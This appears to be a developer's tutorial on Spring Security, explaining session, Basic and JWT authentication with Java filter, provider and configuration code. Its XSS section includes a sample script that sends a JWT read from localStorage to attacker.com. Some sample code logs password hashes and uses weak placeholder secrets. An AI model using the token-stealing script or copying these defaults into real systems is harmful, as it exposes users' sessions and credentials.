# Spring Security with JWT Authentication - Complete Guide

## Table of Contents
1. [Architecture Overview](#architecture-overview)
2. [Authentication Methods Comparison](#authentication-methods-comparison)
3. [Implementation Setup](#implementation-setup)
4. [JWT Deep Dive](#jwt-deep-dive)
5. [Code Implementation](#code-implementation)
6. [Security Considerations](#security-considerations)

---

## NOTE
The authentication server (typically an external server such as Keycloak) generates the token.

## Architecture Overview

### Spring Security Filter Chain Flow

```
Request → Tomcat (Servlet Container) → Filter Chain → Security Filter Chain → Dispatcher Servlet
```

Spring Security operates at the **Filter level**, before requests reach the Dispatcher Servlet. When you add `@EnableWebSecurity`, Spring adds a `SecurityFilterChain` containing multiple filters.

### Base Authentication Architecture

```
Request 
  ↓
Filter Chain
  ↓
Creates 'Authentication' Object (contains credentials + filter info)
  ↓
AuthenticationManager
  ↓
ProviderManager (implementation of AuthenticationManager)
  ↓
AuthenticationProvider (different implementations for each auth method)
  ↓
Authentication Result (Authenticated or Not)
  ↓
SecurityContext Created (stores authentication details)
```

**Key Concept**: For each authentication method, specific security filters are applicable while others are skipped. The `ProviderManager` loops through registered providers and delegates to the one that supports the authentication type.

**OverRide Default Security Classes**

Once the spring-boot-starter-security dependency is added, Spring Security provides default user creation and password logic.

Spring Security’s default authentication classes include the UserDetails interface and the chain
UserDetailsService → UserDetailsManager → InMemoryUserDetailsManager.

We need to override this default behavior based on our requirements.

InMemoryUserDetailsManager is an implementation of UserDetailsManager, which itself is an implementation of UserDetailsService.

When changing the default behavior, we must implement both the UserDetails interface and the UserDetailsService interface.

In UserDetailsService, we must override the loadUserByUsername method to fetch user details from the database instead of in-memory storage like InMemoryUserDetailsManager.

Steps:
 1) Add the Spring Boot Security dependency
 2) Implement UserDetails using UserAuthEntity
 3) Override UserDetailsService with a custom implementation to store and retrieve users from the database
 4) Add password encryption
 5) Allow the /register endpoint without authentication
---

## Authentication Methods Comparison

### 1. Form Login (Stateful) ⚠️

**How it Works:**
```
User enters credentials → Server authenticates → Generates session → Session stored in memory/DB
→ Browser receives session ID in cookie → Future requests include session ID

Since Session stored in memory/DB it's Stateful Authentication Method
```

**Internal Flow - Login:**
```
Username & Password → /login (default URL)
  ↓
AuthenticationManager passes Authentication object
  ↓
UsernamePasswordAuthenticationProvider
  ↓
Uses PasswordEncoder + UserDetailsService
  ↓
Validates stored password vs incoming password
  ↓
Creates Session (in-memory or DB)
```

**Internal Flow - After Login:**
```http
curl 'http://localhost:8080/name?firstName=kamal' \
  -H 'Accept: text/html' \
  -b 'JSESSIONID=563AA21B1265121E4164D2755C2150C0'
```

Once user name and password validated-> springboot send session id in cookie to the browser -> browser stores that ->The browser automatically sends the `JSESSIONID` cookie with each request. Spring Security validates this session ID against stored sessions.
No manual coding is required springboot will handle this session creation & validation logic, since Form Based and Basic Auth is built in with spring security

NOTE : cookie is a OBJ that contains items like session Id,token etc
**Configuration Example:**
```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .csrf(csrf -> csrf.disable()) // ⚠️ Should be ENABLED for session-based auth
        .authorizeHttpRequests(auth -> auth
            .requestMatchers("/auth/register").permitAll()
            .requestMatchers("/secure/**").hasRole("ADMIN") // Authorization
            .anyRequest().authenticated()
        )
        .formLogin(Customizer.withDefaults()); // Default URLs: /login, /logout
        //In here we also can mention how many session a user can create && Public apis we can skip from creating session
    return http.build();
}
```

**Session Storage Options:**
- **In-Memory**: Default, works for single-server deployments
- **Database**: Add `spring-session-jdbc` dependency for multi-pod deployments

```properties
# application.properties for DB session storage
spring.session.store-type=jdbc
spring.session.timeout=100000
spring.session.jdbc.initialize-schema=always
```

**Advantages:**
- Simple implementation (Spring Boot handles it automatically)
- User doesn't send credentials with every request
- Session timeout can be configured

**Disadvantages:**
- **Session Hijacking (XSS)**: If attacker gets session ID via Cross-Site Scripting
- **CSRF Attacks**: Cross-Site Request Forgery (mitigated by CSRF tokens)
- **Scalability Issues**: Multi-pod deployments require DB-based session storage [DB based Hard to manage]
- **Database Overhead**: Session lookups add latency
- **Server State**: Must maintain session state

---

### 2. Basic Authentication (Stateless) ⚠️

**How it Works:**
```
Each request includes Base64-encoded credentials (user name and password) in header:
Authorization: Basic dXNlcm5hbWU6cGFzc3dvcmQ=
```

**Configuration:**
```java
.httpBasic(Customizer.withDefaults())
.csrf(csrf -> csrf.disable()) // Can disable since no session
```

**Security Issues:**
- Base64 is **encoding**, not encryption (easily decoded)
- Credentials sent with **every request**
- Vulnerable to interception without HTTPS
- No built-in token expiration

**Verdict**: Not recommended for production due to security concerns. JWT emerged as the solution.

---

### 3. JWT Authentication (Stateless) ✅

**Why JWT?**
- **Stateless**: Server doesn't maintain session state
- **Self-Contained**: Token includes all necessary user information
- **Scalable**: Any server can verify tokens if secret key is provided to verify (no shared session store needed)
- **Microservices-Friendly**: Tokens can be shared across services

### JWT Authentication Flow

```
Client                                    Server
  |                                         |
  |--- Login (username + password) -------->|
  |                                         | ✓ Verify credentials
  |                                         | ✓ Generate JWT
  |<-------- JWT Token --------------------|
  |                                         |
  | Store JWT (localStorage/cookie)         |
  |                                         |
  |--- API Request + JWT in Header -------->|
  |    Authorization: Bearer <token>        | ✓ Verify signature
  |                                         | ✓ Check expiration
  |                                         | ✓ Extract user info
  |<-------- Response ----------------------|
```

### Why JWT is Stateless

**Traditional Session (Stateful):**
```
Server stores: sessionID → user data (in memory/database)
Client sends: sessionID
Server must: Look up session data for each request
```

**JWT (Stateless):**
```
Server stores: Nothing (just the secret key)
Client sends: Complete JWT token
Server only: Verifies signature mathematically
```

**Benefits:**
- ✅ Easy horizontal scaling (any server can verify)
- ✅ Reduced database load
- ✅ Better for microservices
- ✅ No server-side session management

---

## JWT Structure Deep Dive

### JWT Token Anatomy

A JWT consists of three parts separated by dots (`.`) :
 1) Generated in serverside against user details (in bellow example only userName) with Secret Key (server stored)
 2) Since in token validation, it will check that token is created form same secret key or not
 3) If attacker able to get same token (in CSI we sharing tokens in Teams) he can make requests
```java
String token = Jwts.builder().setSubject(username).setIssuedAt(new Date()).
setExpiration(new Date(System.currentTimeMillis()+expiryMin*60*1000)).
signWith(SIGNING_KEY,SignatureAlgorithm.HS256).compact();
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c

Header.Payload.Signature
```

### 1. Header (Base64 Encoded)
```json
{
  "alg": "HS256",  // Signing algorithm
  "typ": "JWT"      // Token type
}
```

### 2. Payload (Base64 Encoded)
```json
{
  "sub": "user123",           // Subject (user identifier)
  "name": "John Doe",         // Custom claims
  "role": "ROLE_USER",
  "iat": 1516239022,          // Issued at
  "exp": 1516242622           // Expiration time
}
```

### 3. Signature (Encrypted)
```
HMACSHA256(
  base64UrlEncode(header) + "." + base64UrlEncode(payload),
  secret_key
)
```

**Key Point**: The signature ensures **integrity**. If anyone modifies the header or payload, the signature won't match during verification.

### JWT Validation Process

```
1. Server receives token
2. Split token into: header | payload | signature
3. Re-compute signature: HMAC(header + payload, secret_key)
4. Compare computed signature with received signature
5. If match → Token valid
6. If mismatch → Token tampered/invalid
```

### Important Distinctions [Consider as types]

**JWT (JSON Web Token)**
- Standard format for tokens
- Structure: `header.payload.signature`

**JWS (JSON Web Signature)**
- JWT with signature for integrity
- Default JWT implementation
- Payload is **encoded** (not encrypted)

**JWE (JSON Web Encryption)**
- JWT with encrypted payload
- Provides confidentiality
- Use when payload contains sensitive data

**JWK (JSON Web Key)**
- Format for representing cryptographic keys
- Used for key distribution in OAuth/OIDC

---

## Implementation Setup

### Step 1: Add Dependencies

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-security</artifactId>
</dependency>
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-data-jpa</artifactId>
</dependency>
<dependency>
    <groupId>io.jsonwebtoken</groupId>
    <artifactId>jjwt-api</artifactId>
    <version>0.11.5</version>
</dependency>
<dependency>
    <groupId>io.jsonwebtoken</groupId>
    <artifactId>jjwt-impl</artifactId>
    <version>0.11.5</version>
</dependency>
<dependency>
    <groupId>io.jsonwebtoken</groupId>
    <artifactId>jjwt-jackson</artifactId>
    <version>0.11.5</version>
</dependency>
```

### Step 2: Implement UserDetails with Entity

**Default Spring Security Classes:**
```
UserDetails (Interface)
    ↓
UserDetailsService (Interface)
    ↓
UserDetailsManager (Interface)
    ↓
InMemoryUserDetailsManager (Implementation)
```

**Our Custom Implementation:**

```java
@Entity
@Data
@NoArgsConstructor
@AllArgsConstructor
public class UserAuth implements UserDetails {
    // UserDetails is what Spring Security uses internally
    
    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;

    @Column(unique = true, nullable = false)
    private String username;

    @Column(nullable = false)
    private String password;

    private Boolean enabled = true;

    private String role; // ROLE_USER, ROLE_ADMIN

    // ✅ Return actual authorities based on role
    @Override
    public Collection<? extends GrantedAuthority> getAuthorities() {
        return List.of(new SimpleGrantedAuthority(role));
    }

    // ✅ Lombok @Data generates getUsername() and getPassword() automatically
    // Do NOT override them - let Lombok handle it

    @Override
    public boolean isAccountNonExpired() {
        return true;
    }

    @Override
    public boolean isAccountNonLocked() {
        return true;
    }

    @Override
    public boolean isCredentialsNonExpired() {
        return true;
    }

    @Override
    public boolean isEnabled() {
        return this.enabled != null && this.enabled;
    }
}
```

### Step 3: Override UserDetailsService

```java
@Service
public class UserAuthService implements UserDetailsService {
    // This is what Spring Security uses to load users
    
    @Autowired
    private UserAuthRepository userAuthRepository;

    @Autowired
    private PasswordEncoder passwordEncoder;

    @Override
    public UserDetails loadUserByUsername(String username) throws UsernameNotFoundException {
        logger.info("🔍 Loading user: {}", username);
        
        // Load from DB instead of in-memory like InMemoryUserDetailsManager
        UserAuth user = userAuthRepository.findByUsername(username)
                .orElseThrow(() -> new UsernameNotFoundException("User not found: " + username));
        
        logger.info("✅ Found user: {}", user.getUsername());
        logger.info("🔐 Enabled: {}", user.isEnabled());
        logger.info("👤 Role: {}", user.getRole());
        logger.info("🎫 Authorities: {}", user.getAuthorities());
        
        return user;
    }

    public void saveNewUser(UserAuth user) {
        logger.info("💾 Saving new user: {}", user.getUsername());
        
        // Hash password before storing
        String encodedPassword = passwordEncoder.encode(user.getPassword());
        user.setPassword(encodedPassword);
        
        logger.info("🔒 Encoded password: {}", encodedPassword);
        
        user.setRole("ROLE_USER");
        user.setEnabled(true);
        userAuthRepository.save(user);
        
        logger.info("✅ User saved successfully");
    }
}
```

### Step 4: Password Encoding

**Hashing Concepts:**
- **Hashing**: One-way transformation (cannot be reversed)
- When user registers: `hash(password)` → store hash
- When user logs in: `hash(entered_password)` → compare hashes

**Common Password Encoders:**

| Encoder | Security | Speed | Use Case |
|---------|----------|-------|----------|
| BCrypt | High | Slow | ✅ Recommended for passwords |
| SCrypt | Very High | Very Slow | High-security applications |
| PBKDF2 | High | Moderate | Legacy systems |
| Argon2 | Very High | Configurable | Modern applications |
| SHA-256 | Low | Fast | ❌ Not for passwords |
| MD5 | Very Low | Very Fast | ❌ Deprecated |

**Configuration:**
```java
@Bean
public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder(); // Recommended
}
```

### Step 5: Allow Public Endpoints

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .authorizeHttpRequests(auth -> auth
            .requestMatchers("/auth/register", "/generate-token").permitAll()
            .requestMatchers("/secure/**").hasRole("ADMIN")
            .anyRequest().authenticated()
        )
        // ... rest of config
}
```

---

## Code Implementation

### Security Configuration

**Key Differences: Form-Based vs JWT**

| Aspect | Form-Based / Basic | JWT |
|--------|-------------------|-----|
| AuthenticationManager | Created automatically | Must create manually |
| AuthenticationProvider | Created automatically | Must create manually |
| Session | Stateful | Stateless |
| Filters | Built-in | Custom filters needed |

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Autowired
    UserDetailsService userDetailsService;

    @Autowired
    PasswordEncoder passwordEncoder;

    @Autowired
    JWTUtil jwtUtil;

    // For Form-Based and Basic, these are created internally
    // For JWT, we need to create AuthenticationManager with providers manually
    
    @Bean
    public DaoAuthenticationProvider daoAuthenticationProvider() {
        // This provider validates username and password
        DaoAuthenticationProvider provider = new DaoAuthenticationProvider(userDetailsService);
        provider.setPasswordEncoder(passwordEncoder);
        return provider;
    }

    @Bean
    JWTAuthenticationProvider jwtAuthenticationProvider() {
        // Custom provider for JWT validation
        return new JWTAuthenticationProvider(jwtUtil, userDetailsService);
    }

    @Bean
    public AuthenticationManager authenticationManager() {
        // ProviderManager loops through providers
        // DaoProvider: for username/password validation during login
        // JWTProvider: for token validation on subsequent requests
        return new ProviderManager(Arrays.asList(
            daoAuthenticationProvider(), 
            jwtAuthenticationProvider()
        ));
    }

    // ❌ OLD: Form-based or Basic Authentication
    // @Bean - method name changed to disable this
    public SecurityFilterChain filterChainOld(HttpSecurity http) throws Exception {
        http
            .csrf(csrf -> csrf.disable())
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/auth/register").permitAll()
                .requestMatchers("/secure/**").hasRole("ADMIN")
                .anyRequest().authenticated()
            )
            .formLogin(Customizer.withDefaults()); // or .httpBasic()
        
        // NOTE: formLogin & httpBasic automatically create 
        // AuthenticationManager & providers for us
        
        return http.build();
    }

    // ✅ NEW: JWT Authentication
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        // Create custom filters for JWT
        JWTAuthenticationFilter jwtAuthFilter = 
            new JWTAuthenticationFilter(authenticationManager(), jwtUtil);
        JWTValidationFilter jwtValidationFilter = 
            new JWTValidationFilter(authenticationManager());
        JWTRefreshFilter jwtRefreshFilter = 
            new JWTRefreshFilter(authenticationManager(), jwtUtil);
        
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/auth/register", "/generate-token").permitAll()
                .requestMatchers("/secure/**").hasRole("ADMIN")
                .anyRequest().authenticated()
            )
            .sessionManagement(session -> 
                session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .csrf(csrf -> csrf.disable()) // Safe to disable for stateless JWT
            .addFilterBefore(jwtAuthFilter, UsernamePasswordAuthenticationFilter.class)
            .addFilterAfter(jwtValidationFilter, jwtAuthFilter.getClass())
            .addFilterAfter(jwtRefreshFilter, jwtValidationFilter.getClass());
        
        return http.build();
    }
}
```

### JWT Custom Filters

#### 1. JWTAuthenticationFilter (Login & Token Generation)
1) We need to write custom security filters (AuthenticationFilter, ValidationFilter, RefreshTokenFilter) and register them in the Spring Security filter chain.
2) Create a custom authentication object, such as JWTAuthenticationToken.
3) Use JWTUtils to handle token generation and validation logic.
4) Implement a custom AuthenticationProvider (JWTAuthenticationProvider) to process JWTAuthenticationToken.
5) Configure an AuthenticationManager with the required authentication providers (JWTAuthenticationProvider and DaoAuthenticationProvider).

Refresh Token Handling ->
There are multiple ways to generate and manage refresh tokens.
One approach is to send a long-lived refresh token (as an HTTP-only cookie, which cannot be accessed by JavaScript) along with the authentication token after a successful login.
The frontend can then make a separate refresh-token request using this refresh token to generate a new authentication token.
```java
// OncePerRequestFilter ensures filter runs once per request
public class JWTAuthenticationFilter extends OncePerRequestFilter {

    private AuthenticationManager authenticationManager;
    private JWTUtil jwtUtil;

    public JWTAuthenticationFilter(AuthenticationManager authenticationManager, JWTUtil jwtUtil) {
        this.authenticationManager = authenticationManager;
        this.jwtUtil = jwtUtil;
    }

    @Override
    protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response,
                                    FilterChain filterChain) throws ServletException, IOException {

        // Only process /generate-token requests
        // Other requests pass through to next filter
        if (!request.getServletPath().equals("/generate-token")) {
            filterChain.doFilter(request, response);
            return;
        }

        // Parse JSON request body
        ObjectMapper objectMapper = new ObjectMapper();
        JwtLoginRequest loginRequest = objectMapper.readValue(
            request.getInputStream(), 
            JwtLoginRequest.class
        );

        // Create UsernamePasswordAuthenticationToken (an Authentication object)
        // This will be passed to DaoAuthenticationProvider
        UsernamePasswordAuthenticationToken authToken = 
            new UsernamePasswordAuthenticationToken(
                loginRequest.getUsername(), 
                loginRequest.getPassword()
            );
        
        // AuthenticationManager → ProviderManager → loops through providers
        // → DaoAuthenticationProvider validates using UserDetailsService
        Authentication authResult = authenticationManager.authenticate(authToken);

        if (authResult != null && authResult.isAuthenticated()) {
            // Generate access token (15 min expiry)
            String jwtToken = jwtUtil.generateToken(authResult.getName(), 15);
            response.setHeader("Authorization", "Bearer " + jwtToken);

            // Generate refresh token (1 day expiry)
            // Frontend sends this when access token expires to get new token
            String refreshToken = jwtUtil.generateToken(
                authResult.getName(), 
                1 * 24 * 60 // 1 day in minutes
            );
            
            Cookie refreshCookie = new Cookie("refreshToken", refreshToken);
            refreshCookie.setHttpOnly(true); // Prevent JavaScript access (XSS protection)
            refreshCookie.setSecure(true);   // HTTPS only
            refreshCookie.setPath("/refresh-token");
            refreshCookie.setMaxAge(1 * 24 * 60 * 60); // 1 day in seconds
            response.addCookie(refreshCookie);
        }
        
        // Filter chain ends here for /generate-token
        // No need to call filterChain.doFilter() since purpose is achieved
    }
}
```

#### 2. JWTValidationFilter (Token Verification)

```java
public class JWTValidationFilter extends OncePerRequestFilter {
    private final AuthenticationManager authenticationManager;

    public JWTValidationFilter(AuthenticationManager authenticationManager) {
        this.authenticationManager = authenticationManager;
    }

    @Override
    protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, 
                                    FilterChain filterChain) throws ServletException, IOException {
        // Extract JWT from Authorization header
        String bearerToken = extractToken(request);
        
        if (bearerToken != null) {
            // Create custom JWT authentication token
            JwtAuthenticationToken jwtAuthToken = new JwtAuthenticationToken(bearerToken);
            
            // AuthenticationManager → ProviderManager → JWTAuthenticationProvider
            Authentication authResult = authenticationManager.authenticate(jwtAuthToken);
            
            if (authResult.isAuthenticated()) {
                // Store authentication in SecurityContext
                // This makes user info available throughout the request
                SecurityContextHolder.getContext().setAuthentication(authResult);
            }
        }
        
        // Continue filter chain
        // If not authenticated, request will fail in JWTAuthenticationProvider
        filterChain.doFilter(request, response);
    }

    private String extractToken(HttpServletRequest request) {
        String token = request.getHeader("Authorization");
        if (token != null && token.startsWith("Bearer ")) {
            return token.substring(7); // Remove "Bearer " prefix
        }
        return null;
    }
}
```

#### 3. JWTRefreshFilter (Token Refresh)

```java
public class JWTRefreshFilter extends OncePerRequestFilter {
    private final AuthenticationManager authenticationManager;
    private final JWTUtil jwtUtil;

    public JWTRefreshFilter(AuthenticationManager authenticationManager, JWTUtil jwtUtil) {
        this.authenticationManager = authenticationManager;
        this.jwtUtil = jwtUtil;
    }

    @Override
    protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, 
                                    FilterChain filterChain) throws ServletException, IOException {
        // Only process /refresh-token requests
        if (!request.getRequestURI().startsWith("/refresh-token")) {
            filterChain.doFilter(request, response);
            return;
        }
        
        // Extract refresh token from cookie
        String refreshToken = extractRefreshToken(request);
        if (refreshToken == null) {
            response.setStatus(HttpServletResponse.SC_UNAUTHORIZED);
            return;
        }
        
        // Validate refresh token
        JwtAuthenticationToken jwtAuthToken = new JwtAuthenticationToken(refreshToken);
        Authentication authResult = authenticationManager.authenticate(jwtAuthToken);
        
        if (authResult.isAuthenticated()) {
            // Generate new access token
            String newToken = jwtUtil.generateToken(authResult.getName(), 15);
            response.setHeader("Authorization", "Bearer " + newToken);
        }
    }

    private String extractRefreshToken(HttpServletRequest request) {
        Cookie[] cookies = request.getCookies();
        if (cookies == null) return null;
        
        for (Cookie cookie : cookies) {
            if ("refreshToken".equals(cookie.getName())) {
                return cookie.getValue();
            }
        }
        return null;
    }
}
```

### Provider Manager Flow Explanation
Provider manager holds all providers as list, it will ask provides one by one for support in loop
who ever supports will handle the Authenticate OBJ, and for loop will stop
```java
public class ProviderManager implements AuthenticationManager {
    
    public Authentication authenticate(Authentication authentication) {
        // Loop through all registered providers
        for (AuthenticationProvider provider : this.getProviders()) {
            // Check if provider supports this authentication type
            if (provider.supports(authentication.getClass())) {
                // First supporting provider handles authentication
                return provider.authenticate(authentication);
                // Loop stops here - no further providers checked
            }
        }
        throw new ProviderNotFoundException("No provider found");
    }
}
```

**Our Configuration:**
```java
new ProviderManager(Arrays.asList(
    daoAuthenticationProvider(),      // Supports UsernamePasswordAuthenticationToken
    jwtAuthenticationProvider()       // Supports JwtAuthenticationToken
))
```

**Flow Examples:**

**Login Request:**
```
1. JWTAuthenticationFilter creates UsernamePasswordAuthenticationToken
2. ProviderManager loops: checks DaoAuthenticationProvider
3. DaoAuthenticationProvider.supports(UsernamePasswordAuthenticationToken) → true
4. DaoAuthenticationProvider validates credentials
5. Loop stops, JWT generated
```

**Authenticated Request:**
```
1. JWTValidationFilter creates JwtAuthenticationToken
2. ProviderManager loops: 
   - DaoAuthenticationProvider.supports(JwtAuthenticationToken) → false
   - JwtAuthenticationProvider.supports(JwtAuthenticationToken) → true
3. JwtAuthenticationProvider validates token
4. Loop stops, request proceeds
```

---

## Security Considerations

### JWT Challenges & Solutions

#### 1. Token Invalidation

**Problem**: How to invalidate a token before expiration (e.g., user logout, account compromised)?

**Solutions:**

**A. Token Blacklist (Database)**
```java
// Store revoked tokens in database
@Entity
public class RevokedToken {
    @Id
    private String tokenId;
    private LocalDateTime revokedAt;
    private LocalDateTime expiresAt;
}

// Check during validation
public boolean isTokenRevoked(String tokenId) {
    return revokedTokenRepository.existsByTokenId(tokenId);
}
```

**B. Short Token Lifetime**
```java
// Generate short-lived access tokens (15 minutes)
String accessToken = jwtUtil.generateToken(username, 15);

// Use refresh tokens for extended sessions
String refreshToken = jwtUtil.generateToken(username, 1440); // 24 hours
```

**C. Redis Cache for Blacklist**
```java
// Store revoked tokens in Redis (faster than DB)
@Autowired
private RedisTemplate<String, String> redisTemplate;

public void revokeToken(String tokenId, long expirySeconds) {
    redisTemplate.opsForValue().set(
        "revoked:" + tokenId, 
        "true", 
        expirySeconds, 
        TimeUnit.SECONDS
    );
}
```

#### 2. JWT is Encoding, Not Encryption

**Important**: JWT payload is **Base64 encoded**, not encrypted!

```
// Anyone can decode the payload
Base64.decode("eyJzdWIiOiJ1c2VyMTIzIn0=")
→ {"sub":"user123","email":"user@example.com"}
```

**Solutions:**

**A. Don't Store Sensitive Data**
```java
// ❌ BAD: Sensitive data in payload
{
  "sub": "user123",
  "ssn": "123-45-6789",
  "creditCard": "4111111111111111"
}

// ✅ GOOD: Only identifiers
{
  "sub": "user123",
  "role": "ROLE_USER",
  "exp": 1640000000
}
```

**B. Use JWE (JSON Web Encryption)**
```java
// Encrypt the entire payload
// Library: nimbus-jose-jwt
JWEHeader header = new JWEHeader(
    JWEAlgorithm.DIR, 
    EncryptionMethod.A128GCM
);
Payload payload = new Payload(claims.toString());
JWEObject jwe = new JWEObject(header, payload);
jwe.encrypt(new DirectEncrypter(secretKey));
String encryptedToken = jwe.serialize();
```

#### 3. Token Theft & XSS/CSRF

**XSS (Cross-Site Scripting) Attack:**
```javascript
// Attacker injects malicious script
<script>
  // Steals JWT from localStorage
  fetch('https://attacker.com/steal?token=' + localStorage.getItem('jwt'));
</script>
```

**Protection Strategies:**

**A. HttpOnly Cookies (Protects against XSS)**
```java
Cookie jwtCookie = new Cookie("jwt", token);
jwtCookie.setHttpOnly(true);  // JavaScript cannot access
jwtCookie.setSecure(true);     // HTTPS only
jwtCookie.setSameSite("Strict"); // CSRF protection
response.addCookie(jwtCookie);
```

**B. Input Validation & Output Encoding**
```java
// Validate all user inputs
public String sanitizeInput(String input) {
    return Jsoup.clean(input, Safelist.basic());
}

// Use CSP headers
response.setHeader(
    "Content-Security-Policy", 
    "script-src 'self'"
);
```

**C. CSRF Tokens (For Cookie-Based JWT)**
```java
// Generate CSRF token
String csrfToken = UUID.randomUUID().toString();
session.setAttribute("CSRF_TOKEN", csrfToken);

// Validate on requests
@PostMapping("/transfer")
public void transfer(@RequestHeader("X-CSRF-Token") String token) {
    if (!token.equals(session.getAttribute("CSRF_TOKEN"))) {
        throw new InvalidCsrfTokenException();
    }
}
```

#### 4. Token Replay Attacks

**Problem**: Attacker intercepts valid token and reuses it.

**Solutions:**

**A. Short Expiration Times**
```java
jwtUtil.generateToken(username, 15); // 15 minutes
```

**B. Token Binding (IP Address)**
```java
public String generateToken(String username, String ipAddress) {
    Claims claims = Jwts.claims().setSubject(username);
    claims.put("ip", ipAddress);
    return Jwts.builder()
        .setClaims(claims)
        .signWith(key)
        .compact();
}

public boolean validateToken(String token, String requestIp) {
    String tokenIp = getClaimFromToken(token, "ip");
    return tokenIp.equals(requestIp);
}
```

**C. Use HTTPS Always**
```properties
# application.properties
server.ssl.enabled=true
server.ssl.key-store=classpath:keystore.p12
server.ssl.key-store-password=password
```

### Security Best Practices Summary

| Practice | Implementation |
|----------|----------------|
| **Short token lifetime** | 15-30 minutes for access tokens |
| **Refresh tokens** | Long-lived (1-7 days), stored securely |
| **HTTPS only** | Prevent token interception |
| **HttpOnly cookies** | Protect against XSS |
| **Input validation** | Prevent XSS attacks |
| **CSRF tokens** | For cookie-based auth |
| **Token blacklist** | For logout / revocation |
| **No sensitive data** | Keep payload minimal |
| **Strong secrets** | 256-bit keys minimum |
| **Algorithm validation** | Prevent "none" algorithm attack |

### Environment Configuration

```properties
# application.properties

# JWT Configuration
jwt.secret=${JWT_SECRET:your-256-bit-secret-key-here}
jwt.access-token-validity=900000    # 15 minutes in ms
jwt.refresh-token-validity=86400000 # 24 hours in ms

# Session (if using form-based)
server.servlet.session.timeout=30m
spring.session.store-type=jdbc  # For distributed systems

# Security Headers
server.servlet.session.cookie.http-only=true
server.servlet.session.cookie.secure=true
server.servlet.session.cookie.same-site=strict

# HTTPS
server.ssl.enabled=true
server.port=8443
```

---
